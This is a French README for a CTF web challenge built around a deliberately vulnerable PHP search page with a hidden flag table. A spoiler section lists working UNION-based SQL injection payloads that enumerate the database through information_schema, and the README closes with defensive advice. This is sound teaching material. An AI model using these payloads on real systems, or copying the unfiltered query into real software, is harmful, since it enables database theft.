# Challenge CTF : injection SQL UNION-based

Challenge web que j'ai conçu pour le CTF organisé à l'ENSIAS (École Nationale Supérieure d'Informatique et d'Analyse des Systèmes, Rabat). <!-- préciser l'édition et l'année, ex. MCSC 2023 -->

## Le challenge

Une page de recherche en PHP interroge une base MariaDB sans filtrer l'entrée utilisateur. Le flag se trouve dans une table que le joueur ne voit pas. Pour le récupérer, il doit exploiter une injection SQL de type UNION.

**Catégorie** : Web · **Difficulté** : facile à moyenne · **Compétences visées** : injection SQL, énumération d'un SGBD, `information_schema`

## Contenu du dépôt

| Fichier | Rôle |
| --- | --- |
| `index.php` | Page vulnérable (recherche) |
| `script.js` | Script côté client |
| `sqli.sql` | Création de la base et des tables, dont la table secrète |

## Lancer le challenge en local

1. Importer `sqli.sql` dans MariaDB ou MySQL.
2. Renseigner les identifiants de la base dans `index.php`.
3. Servir le dossier avec PHP : `php -S localhost:8000`.

## Solution

<details>
<summary>Afficher la démarche (spoiler)</summary>

1. Trouver le nombre de colonnes : `' UNION SELECT 1,2,3,4 -- -` fonctionne, donc 4 colonnes.
2. Identifier le SGBD : `' UNION SELECT 1,2,3,@@version -- -` renvoie MariaDB.
3. Obtenir le nom de la base : `' UNION SELECT 1,2,3,DATABASE() -- -` renvoie `sqli`.
4. Lister les tables : `' UNION SELECT 1,2,3,group_concat(table_name) FROM information_schema.tables WHERE table_schema='sqli' -- -`
5. Lister les colonnes de la table `secret` : `' UNION SELECT 1,2,3,group_concat(column_name) FROM information_schema.columns WHERE table_name='secret' -- -`
6. Lire le contenu de `secret` avec une dernière requête UNION pour obtenir le flag.

</details>

## Bonnes pratiques pour s'en protéger

- Requêtes préparées (PDO avec paramètres liés)
- Compte de base de données avec des droits minimaux
- Ne jamais afficher les erreurs SQL à l'utilisateur

> Code volontairement vulnérable, à usage pédagogique uniquement. Ne pas déployer sur un serveur exposé.
